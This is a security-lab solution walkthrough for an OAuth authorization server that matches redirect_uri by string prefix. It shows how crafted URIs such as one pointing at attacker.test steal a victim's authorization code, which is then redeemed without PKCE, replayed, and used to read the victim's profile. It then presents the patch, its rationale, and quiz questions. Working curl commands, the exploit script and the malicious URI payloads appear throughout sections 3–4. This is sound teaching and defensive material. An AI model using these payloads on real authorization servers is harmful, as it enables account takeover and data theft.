# Solution — Lab 09.3 OAuth: `redirect_uri` prefix matching → code theft

> **Spoiler warning.** This is the full answer. Try both hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 40–60 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/09-authn-authz/labs/oauth-redirect-uri`. Standard library only. Nothing is really sent to `attacker.test`; we read the `Location` header the AS returns, which is exactly what the attacker's web server would receive.

---

## 1. The bug in one paragraph

`vulnerable/server.py` is a tiny OAuth 2.0 authorization server (AS). It has three weaknesses that chain together:

1. `redirect_uri_ok()` checks the requested redirect URI with a **string prefix** match against the registered value `https://client.example.com`:
   ```python
   return any(uri.startswith(r) for r in client["redirect_uris"])   # BUG: prefix match
   ```
   `https://client.example.com.attacker.test/steal` starts with that string, but its host is `client.example.com.attacker.test`, which the attacker owns.
2. **PKCE is optional** in `/token` (`if rec["challenge"]:` only checks when the client sent one), and the client is public (no secret), so whoever holds a code can redeem it.
3. Codes are looked up with `CODES.get(...)`, never deleted, so they can be **replayed**.

A victim who is already signed in to the AS clicks the attacker's link, the AS sends the victim's fresh authorization code to the attacker's host, and the attacker trades it for an access token and reads the victim's profile.

## 2. Background you need

The authorization code flow, simplified (full diagram in the module README, [section 4.2](../../README.md#42-authorization-code-flow-with-pkce-the-one-to-know-cold)):

```
 browser ── GET /authorize?client_id&redirect_uri&state[&code_challenge] ──► AS
 browser ◄── 302 Location: <redirect_uri>?code=XYZ&state=... ─────────────── AS
 browser ── GET <redirect_uri>?code=XYZ ──► whoever owns redirect_uri's host
 that host ── POST /token code=XYZ, redirect_uri, client_id[, code_verifier] ──► AS
 that host ◄── access_token ──────────────────────────────────────────────────  AS
```

The **redirect URI is where the code goes**, so the AS must be sure it belongs to the client. Two other defences matter:

- **PKCE** (RFC 7636): the client invents a random `code_verifier`, sends `code_challenge = BASE64URL(SHA256(verifier))` to `/authorize`, and must present the verifier at `/token`. A stolen code alone is useless.
- **Single-use, short-lived codes**, bound to the client and redirect URI.

RFC 9700 (OAuth Security BCP) requires **exact string matching** of redirect URIs, and OAuth 2.1 makes PKCE mandatory. Attack (a) in README [section 4.4](../../README.md#44-attacks) lists the URI shapes that beat lax matching.

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable AS

```bash
# dir: modules/09-authn-authz/labs/oauth-redirect-uri
python3 vulnerable/server.py 19093 &
PID=$!
```

The victim's signed-in AS session is simulated by the cookie `as_session=victim-session-cookie`. We'll send it with curl, playing the victim's browser.

### Step 2 — Confirm the prefix check (LAB Setup)

```bash
curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=https://client.example.com.attacker.test/x&state=1" \
     -H 'Cookie: as_session=victim-session-cookie' | grep -i location
```

```
Location: https://client.example.com.attacker.test/x?code=LPTYwjFIY32wWjcinI6d0g&state=1
```

**What it means:** the AS issued a code and told the browser to go to the attacker's host. A totally foreign URI *is* rejected, which is why this check looks like it works in casual testing:

```bash
curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=https://evil.test/x&state=1" \
     -H 'Cookie: as_session=victim-session-cookie' | tail -1; echo
```

```
{"error": "invalid redirect_uri"}
```

And without the victim's cookie there's no code at all, which is why the attacker needs the *victim's* browser to make the request:

```bash
curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=https://client.example.com.attacker.test/x&state=1" | tail -1; echo
```

```
{"error": "login_required"}
```

### Step 3 — Which URIs pass a prefix check but leave the client's control? (LAB step 1)

Ask a real URL parser which host each one points at:

```bash
python3 -c "from urllib.parse import urlsplit as u
for x in ['https://client.example.com.attacker.test/steal','https://client.example.com@attacker.test/steal','https://client.example.com/callback/../../redirect?to=https://attacker.test']: print(x,'-> host',u(x).hostname)"
```

```
https://client.example.com.attacker.test/steal -> host client.example.com.attacker.test
https://client.example.com@attacker.test/steal -> host attacker.test
https://client.example.com/callback/../../redirect?to=https://attacker.test -> host client.example.com
```

```
 "https://client.example.com" is a prefix of all three:

 https://client.example.com.attacker.test/steal       DNS suffix: a subdomain of attacker.test
         └──────── host ───────────────┘

 https://client.example.com@attacker.test/steal       userinfo: "client.example.com" is a username,
         └─ userinfo ─────┘ └─ host ──┘               the real host is attacker.test

 https://client.example.com/callback/../../redirect?to=https://attacker.test
                                                       host is legit, but the path escapes /callback
                                                       and hits an open redirect on the client
```

The third shape needs an open redirect on the client site to finish the job; it's listed because path-prefix checks (`startswith("https://client.example.com/callback")`) fall to it.

### Step 4 — Steal the code (LAB step 2)

The attacker's phishing link makes the victim's browser request this URL. We play the browser and capture the `Location` header, which is what lands in the attacker's server log:

```bash
LOC=$(curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=https://client.example.com.attacker.test/steal&state=xyz" \
      -H 'Cookie: as_session=victim-session-cookie' | grep -i '^location' | tr -d '\r'); echo "$LOC"
CODE=$(echo "$LOC" | sed 's/.*code=\([^&]*\).*/\1/'); echo CODE=$CODE
```

```
Location: https://client.example.com.attacker.test/steal?code=bx79fjLl0xnYX607_mJGFw&state=xyz
CODE=bx79fjLl0xnYX607_mJGFw
```

The victim saw nothing: they're already signed in and consent is remembered, so the AS redirected immediately.

### Step 5 — Redeem the code and read the victim's profile

```bash
curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com.attacker.test/steal&client_id=webapp"; echo
```

```
{"access_token": "TPlZlX8pBoEIB71CCT8Tm814WwM9jTtl", "token_type": "Bearer", "expires_in": 3600}
```

**Why `/token` accepts it:** the checks in `do_POST` are
- code exists and isn't expired: yes;
- `client_id` matches: `webapp` is public information;
- `redirect_uri` matches the one used at `/authorize`: yes, the attacker used the same evil URI both times (this binding only proves consistency, not legitimacy);
- PKCE: `rec["challenge"]` is `None` because the attacker never sent one, so the whole PKCE block is skipped;
- client authentication: none, it's a public client.

The vulnerable AS also never deletes codes, so **the same code works again**:

```bash
R=$(curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com.attacker.test/steal&client_id=webapp"); echo "replay: $R"
AT=$(echo "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
curl -s localhost:19093/userinfo -H "Authorization: Bearer $AT"; echo
```

```
replay: {"access_token": "NkvkNZV_zmgzmqq5wwSt-hZad21xtBPB", "token_type": "Bearer", "expires_in": 3600}
{"sub": "victim", "email": "victim@corp.example", "name": "Vic Tim"}
```

The attacker is now reading the victim's data. Note that the redirect-URI binding at `/token` *does* work as designed: presenting the code with a different `redirect_uri` fails:

```bash
curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com/callback&client_id=webapp"; echo
```

```
{"error": "invalid_grant"}
```

### Step 6 — Run the provided exploit and stop the server

```bash
python3 exploit/exploit.py 19093; echo "exit code: $?"
kill $PID
```

```
[*] redirect_uri=https://client.example.com.attacker.test/steal
    -> 302 Location host=client.example.com.attacker.test 
    attacker's server receives code=XGq4EN2_QN3ACEJsEHzYqA
    /token -> 200 {'access_token': 'jqeWO-Pp8j2_PHUTDynZivSiXb5IEtxF', 'token_type': 'Bearer', 'expires_in': 3600}
    /userinfo -> 200 {'sub': 'victim', 'email': 'victim@corp.example', 'name': 'Vic Tim'}
EXPLOIT SUCCEEDED: victim's code stolen and redeemed
exit code: 0
```

The first URI shape already wins, so the exploit stops there.

### Step 7 — The patched AS (LAB step 3)

```bash
python3 patched/server.py 19093 &
PID=$!
for ru in https://client.example.com.attacker.test/steal https://client.example.com https://client.example.com/callback; do
  echo "== $ru"
  curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=$ru&state=1" \
       -H 'Cookie: as_session=victim-session-cookie' | grep -iE '^(HTTP|location)|error'
done
```

```
== https://client.example.com.attacker.test/steal
HTTP/1.0 400 Bad Request
{"error": "invalid_request", "error_description": "unregistered redirect_uri"}
== https://client.example.com
HTTP/1.0 400 Bad Request
{"error": "invalid_request", "error_description": "unregistered redirect_uri"}
== https://client.example.com/callback
HTTP/1.0 400 Bad Request
{"error": "invalid_request", "error_description": "PKCE S256 required"}
```

**What it means:** the registered URI is now the full `https://client.example.com/callback`, compared exactly. The bare origin is rejected too. Even the correct URI is refused without PKCE. Critically, the errors are **400 with no `Location` header**: the AS never redirects to a URI it hasn't validated (if it redirected errors to the requested URI, it would turn into an open redirect).

Now a legitimate PKCE flow, the way a real client does it:

```bash
V=$(python3 -c 'import secrets;print(secrets.token_urlsafe(48))')
C=$(python3 -c "import base64,hashlib,sys;print(base64.urlsafe_b64encode(hashlib.sha256(sys.argv[1].encode()).digest()).rstrip(b'=').decode())" "$V")
echo "verifier=$V"; echo "challenge=$C"
LOC=$(curl -si "localhost:19093/authorize?response_type=code&client_id=webapp&redirect_uri=https://client.example.com/callback&state=s1&code_challenge=$C&code_challenge_method=S256" \
      -H 'Cookie: as_session=victim-session-cookie' | grep -i '^location' | tr -d '\r'); echo "$LOC"
CODE=$(echo "$LOC" | sed 's/.*code=\([^&]*\).*/\1/')
```

```
verifier=0B8Ls7wAgPE6Rgy5ojkw5vT_01EqT2HqouJO9uxZWS64odXWXqkce-F5C10iUF3e
challenge=QISDv4dTjzD-O8iJEQlpqeTcfXneNB5Roq8p64IRiCc
Location: https://client.example.com/callback?code=p-LO2WrtkfV7kJf8Xq4kASKjr9ExjU7pcCcnsHJKQbw&state=s1
```

Pretend this code leaked anyway (Referer, logs, a malicious app). Try redeeming it **without** the verifier:

```bash
curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com/callback&client_id=webapp"; echo
```

```
{"error": "invalid_grant"}
```

That failed attempt also **burned** the code (`CODES.pop` runs before the checks), so the leaked code is dead for everyone. Get a fresh code by re-running the `LOC=...` and `CODE=...` lines, then redeem it properly, then replay it:

```bash
R=$(curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com/callback&client_id=webapp&code_verifier=$V"); echo "$R"
curl -s localhost:19093/token -d "grant_type=authorization_code&code=$CODE&redirect_uri=https://client.example.com/callback&client_id=webapp&code_verifier=$V"; echo
AT=$(echo "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
curl -s localhost:19093/userinfo -H "Authorization: Bearer $AT"; echo
```

```
{"access_token": "9mHeVxTKayim-T6PCB57vGHyx0Ys4fo1nw6x4qadxuo", "token_type": "Bearer", "expires_in": 600}
{"error": "invalid_grant"}
{"sub": "victim", "email": "victim@corp.example", "name": "Vic Tim"}
```

The first redemption works, the replay is rejected, and the legitimate client gets the profile.

```bash
python3 exploit/exploit.py 19093; echo "exit code: $?"
python3 exploit/exploit.py 19093 --legit; echo "exit code: $?"
kill $PID
```

```
[*] redirect_uri=https://client.example.com.attacker.test/steal
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
[*] redirect_uri=https://client.example.com@attacker.test/steal
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
[*] redirect_uri=https://client.example.com/callback/../../redirect?to=https://attacker.test
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
EXPLOIT FAILED
exit code: 1
legit flow: authorize 302, userinfo 200 {'sub': 'victim', 'email': 'victim@corp.example', 'name': 'Vic Tim'}
code replay -> 400 (must be 400)
exit code: 0
```

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
VICTIM_COOKIE = "as_session=victim-session-cookie"
...
st, h, body = call(port, "GET", "/authorize?" + urlencode(q), {"Cookie": VICTIM_COOKIE})
return st, h.get("Location"), body
```
`authorize()` plays the victim's browser: it carries the AS session cookie and uses `http.client`, which does **not** follow redirects, so we can read `Location`. In a real attack the browser would follow it and the attacker's server would log the query string.

```python
for evil in ("https://client.example.com.attacker.test/steal",
             "https://client.example.com@attacker.test/steal",
             "https://client.example.com/callback/../../redirect?to=https://attacker.test"):
```
The three URI shapes from step 3, tried in order.

```python
code = parse_qs(urlsplit(loc).query).get("code", [None])[0]
st, _, tok = redeem(port, code, evil)
```
Extract the code and redeem it at `/token` with the same evil `redirect_uri` (it must match the one used at `/authorize`). `redeem()` sends no `code_verifier` because the attacker never started PKCE.

```python
st, _, prof = call(port, "GET", "/userinfo", {"Authorization": "Bearer " + tok["access_token"]})
if st == 200 and prof.get("email"):
    print("EXPLOIT SUCCEEDED: victim's code stolen and redeemed")
```
Proof of impact: the victim's email from `/userinfo`.

The `--legit` branch runs a correct PKCE flow against the exact URI and then replays the code, requiring a 400.

## 5. The fix, explained

```diff
-CLIENTS = {"webapp": {"redirect_uris": ["https://client.example.com"], "public": True}}
+CLIENTS = {"webapp": {"redirect_uris": ["https://client.example.com/callback"], "public": True}}

 # /authorize
-            if not client or q.get("response_type") != "code":
-                return self.send(400, {"error": "invalid_request"})
-            if not redirect_uri_ok(client, q.get("redirect_uri", "")):
-                return self.send(400, {"error": "invalid redirect_uri"})
+            # Validate client and redirect_uri BEFORE anything else; never redirect to an unvalidated URI.
+            if not client or q.get("redirect_uri") not in client["redirect_uris"]:
+                return self.send(400, {"error": "invalid_request", "error_description": "unregistered redirect_uri"})
+            if q.get("response_type") != "code":
+                return self.send(400, {"error": "unsupported_response_type"})
+            if client["public"] and (q.get("code_challenge_method") != "S256" or len(q.get("code_challenge", "")) < 43):
+                return self.send(400, {"error": "invalid_request", "error_description": "PKCE S256 required"})
 ...
-            code = secrets.token_urlsafe(16)
+            code = secrets.token_urlsafe(32)
-                           "challenge": q.get("code_challenge"), "exp": time.time() + 600}
+                           "challenge": q["code_challenge"], "exp": time.time() + 60}

 # /token
-        rec = CODES.get(f.get("code"))
+        rec = CODES.pop(f.get("code", ""), None)                 # single use, even on failure
 ...
-        if rec["challenge"]:                                     # BUG: PKCE only if the client opted in
-            v = f.get("code_verifier", "")
-            calc = base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b"=").decode()
-            if calc != rec["challenge"]:
-                return self.send(400, {"error": "invalid_grant"})
+        if not hmac.compare_digest(s256(f.get("code_verifier", "")), rec["challenge"]):
+            return self.send(400, {"error": "invalid_grant"})
```

Why each change closes the hole:

1. **Exact match on full registered URIs** (`in client["redirect_uris"]` is list membership, i.e. string equality). There is no parsing, no prefix, no normalization, so no parser differential to exploit. Registering the full path (`/callback`) also stops path tricks.
2. **No redirect on error.** The redirect URI is validated before anything else and failures return a 400 page. Redirecting errors to an unvalidated URI would create an open redirect.
3. **PKCE S256 mandatory** for the public client, with a minimum challenge length (43 chars = 256 bits base64url). At `/token` the verifier is always checked, so a stolen code can't be redeemed without the secret that never left the legitimate client. `plain` is not accepted.
4. **Single-use codes**: `pop` removes the code on the first attempt, *even if that attempt fails*, so a leaked code can be tried exactly once and a replay becomes a detectable event.
5. **Shorter lifetime and longer codes**: 60 s instead of 600 s, 256 bits instead of 128. Smaller window, no guessing.
6. `hmac.compare_digest` for the verifier comparison (constant time; good hygiene).

**What it still does NOT cover:**
- **Client-side `state` / login CSRF.** The *client* must bind `state` (or the PKCE verifier) to the user's session and check it on callback. The AS can't do that for it.
- **Open redirects on the registered callback page itself.** If `/callback` has a `?next=` open redirect, codes can still leak through `Referer` or the redirect chain.
- **Mix-up attacks** between multiple authorization servers (use the `iss` response parameter, RFC 9207).
- **Revoking tokens on replay.** The spec recommends revoking tokens already issued from a code that's replayed; this AS only rejects the replay.
- **Token leakage after redemption**, consent phishing, scope abuse.

## 6. Verify

```bash
# dir: modules/09-authn-authz/labs/oauth-redirect-uri
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[*] redirect_uri=https://client.example.com.attacker.test/steal
    -> 302 Location host=client.example.com.attacker.test 
    attacker's server receives code=JtHoU6Y4ut_ceW9qqQ57RA
    /token -> 200 {'access_token': 'cA0wxtmUjOCDtIn0CI7PioIX70sTpWiC', 'token_type': 'Bearer', 'expires_in': 3600}
    /userinfo -> 200 {'sub': 'victim', 'email': 'victim@corp.example', 'name': 'Vic Tim'}
EXPLOIT SUCCEEDED: victim's code stolen and redeemed
== exploit vs patched ==
[*] redirect_uri=https://client.example.com.attacker.test/steal
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
[*] redirect_uri=https://client.example.com@attacker.test/steal
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
[*] redirect_uri=https://client.example.com/callback/../../redirect?to=https://attacker.test
    -> 400 Location host=None {'error': 'invalid_request', 'error_description': 'unregistered redirect_uri'}
EXPLOIT FAILED
== functional check vs patched ==
legit flow: authorize 302, userinfo 200 {'sub': 'victim', 'email': 'victim@corp.example', 'name': 'Vic Tim'}
code replay -> 400 (must be 400)
PASS: exploit succeeds on vulnerable, fails on patched
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `{"error": "login_required"}` from `/authorize` | You forgot the victim's cookie. | Add `-H 'Cookie: as_session=victim-session-cookie'`. |
| `curl` follows the redirect and fails with "Could not resolve host" | You used `-L`. | Drop `-L`; use `-si` and read the `Location` header. |
| `$CODE` contains `&state=...` or a stray `\r` | Header parsing. | Use `tr -d '\r'` and the `sed 's/.*code=\([^&]*\).*/\1/'` from step 4. |
| `/token` returns `invalid_grant` with a fresh code | `redirect_uri` at `/token` differs from the one used at `/authorize`, or (patched) wrong/missing `code_verifier`, or the code was already used or older than 60 s. | Use the identical URI; on the patched AS get a new code and redeem within a minute. |
| Patched `/authorize` says `PKCE S256 required` even with a challenge | Challenge shorter than 43 chars, or `code_challenge_method` missing/`plain`. | Compute `BASE64URL(SHA256(verifier))` without padding and send `code_challenge_method=S256`. |
| Your own patch breaks the `--legit` check | You registered `https://client.example.com` instead of the full `/callback` URI, or used `startswith`/regex. | Store the exact full URI and compare with `==`/`in` on the list. |
| `Address already in use` | Earlier server still on 19093. | `kill $PID` or find it with `ps aux \| grep server.py`. |

## 8. Check your understanding

1. The vulnerable AS binds the code to `redirect_uri` at `/token`. Why didn't that stop the attack?
<details><summary>Answer</summary>
The binding only proves the same URI was used at both steps. The attacker controls both requests (the victim's browser was steered to the evil URI at `/authorize`, and the attacker sends the evil URI again at `/token`), so the check is satisfied. It protects against codes being *moved* to a different URI, not against an evil URI being accepted in the first place.
</details>

2. Suppose the redirect URI check were perfect but PKCE stayed optional. Name a way the code could still leak.
<details><summary>Answer</summary>
`Referer` headers from the callback page to third-party resources, server or proxy logs that record query strings, browser history, an open redirect on the client, or (on mobile) a malicious app registered for the same custom URI scheme. Without PKCE any of those leaked codes is redeemable by a public client's attacker.
</details>

3. Why must the AS show an error page instead of redirecting to the requested URI with `?error=...`?
<details><summary>Answer</summary>
If the URI failed validation, the AS doesn't know who owns it. Redirecting there turns the AS into an open redirect that attackers can use in phishing links that start on a trusted domain. RFC 6749 §4.1.2.1 says not to redirect when the redirect URI is invalid.
</details>

4. Why does the patched `/token` delete the code *before* checking the verifier?
<details><summary>Answer</summary>
So a code can be tried only once. If deletion happened only on success, an attacker holding a leaked code could keep trying verifiers (or wait for the legitimate client to fail). Burning it on first use also means a later legitimate redemption fails loudly, which is a replay signal you can alert on and use to revoke the grant.
</details>

5. Why is `https://client.example.com@attacker.test/steal` dangerous, given that it starts with the legitimate origin?
<details><summary>Answer</summary>
In URL syntax the part before `@` is *userinfo* (a username). The host is `attacker.test`. Browsers follow it to the attacker. A string prefix check doesn't parse URLs, so it sees the legitimate-looking start and approves it. Only exact comparison of the full string avoids every such parser trick.
</details>
